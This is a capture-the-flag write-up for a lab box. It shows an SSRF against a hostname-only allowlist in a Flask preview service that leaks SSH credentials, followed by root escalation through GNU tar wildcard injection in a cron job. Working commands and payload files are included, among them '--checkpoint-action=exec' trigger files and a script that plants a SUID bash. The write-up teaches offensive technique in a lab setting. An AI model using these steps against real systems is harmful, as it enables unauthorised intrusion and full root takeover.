# Volt Labs — URL Preview Service: CTF Writeup

**Target:** 10.113.176.103  
**Initial access:** web → SSRF → SSH creds  
**Privilege escalation:** root cron `tar czf ... *` → GNU tar wildcard injection (`--checkpoint-action=exec`)

## 1. Recon

```bash
nmap -sC -sV -p- 10.113.176.103

gobuster dir -u http://10.113.176.103/ \
  -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

Directory brute force yielded nothing useful. Nmap exposed FTP with anonymous login and port 80 (Flask app).

## 2. FTP → source disclosure

```bash
ftp 10.113.176.103
# anonymous / anonymous

ftp> get backup.tar.gz

tar xzf backup.tar.gz -C voltlabs-preview/
```

Contents:

```text
app.py  cert.pem  key.pem  README.md  requirements.txt
```

## 3. Source review — SSRF in `app.py`

Key snippet from `/preview`:

```python
ALLOWED_HOSTS = {"kestrel.thm"}

host = (urlparse(target).hostname or "").lower()
if host not in ALLOWED_HOSTS:
    return page("Preview Blocked", ...), 403

r = requests.get(target, timeout=3)
```

Notes:

- Only the hostname is checked — no scheme, no port, no path restriction.
- `kestrel.thm` resolves to `127.0.0.1` via `/etc/hosts` on the box.
- There's a local-only admin endpoint at `/admin/` that requires `remote_addr` to start with `127.`:

```python
@app.route("/admin/")
@app.route("/admin/<path:p>")
def admin(p="index"):
    if not request.remote_addr.startswith("127."):
        abort(403)
    if p == "notes":
        with open("/opt/voltlabs-preview/admin_notes.txt") as f:
            return "<pre>" + f.read() + "</pre>"
```

Exploit: the server fetches any URL whose hostname is `kestrel.thm`, and that host resolves to `127.0.0.1` — so the app itself performs a loopback request to `/admin/notes`.

## 4. Exploit SSRF → admin notes

```text
http://10.113.176.103/preview?url=http://kestrel.thm/admin/notes
```

Response (`/opt/voltlabs-preview/admin_notes.txt`):

```text
=== INTERNAL ===
SSH access for staging:
  user: webdev
  pass: V0ltLabs#summer
- Mara
```

## 5. SSH as `webdev` → user flag

```bash
ssh webdev@10.113.176.103
# password: V0ltLabs#summer

cat ~/user.txt
```

```text
THM{REDACTED}
```

## 6. Privesc — cron + GNU tar wildcard injection

Enumerate processes with `pspy`:

```bash
./pspy64
```

Observed every minute:

```text
2026/12/18 14:49:01 CMD: UID=0  PID=1862 | tar czf /var/backups/uploads.tgz *
```

Find the cron definition:

```bash
cat /etc/crontab /etc/cron.d/* 2>/dev/null
```

```text
# Volt Labs staging backup - runs as root
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

* * * * * root cd /opt/backups && tar czf /var/backups/uploads.tgz *
```

The `*` expands in `/opt/backups`, which is `webdev`-writable:

```bash
ls -ld /opt/backups
# drwxrwx--- 2 webdev webdev /opt/backups
```

`/var/backups` (the output path) is root-only — that's a red herring.

### The trick

GNU tar treats argv entries starting with `--` as options, not files. Since `*` expands `--`-prefixed filenames first (they sort before letters) and the cron runs as root, a filename like `--checkpoint=1` plus `--checkpoint-action=exec=...` makes tar execute a command at the first checkpoint.

Two constraints on the filenames:

- No `/` allowed (it's a path separator → `touch: No such file or directory`).
- So put the payload script in the same directory and reference it by bare name.

### Payload + trigger files

```bash
cd /opt/backups

cat > p.sh <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF

chmod +x p.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh p.sh'
```

Resulting argv seen by tar on the next tick:

```text
tar czf /var/backups/uploads.tgz --checkpoint=1 --checkpoint-action=exec=sh p.sh ...
```

`exec=` is run via `/bin/sh -c`, and the cron already `cd`'d into `/opt/backups`, so `sh p.sh` resolves.

### Get root shell

Wait ≤ 60s, then:

```bash
ls -la /tmp/rootbash
# -rwsr-xr-x 1 root root /tmp/rootbash

/tmp/rootbash -p

id
# uid=1001(webdev) gid=1001(webdev) euid=0(root)

cat /root/flag.txt
```

```text
THM{REDACTED}
```
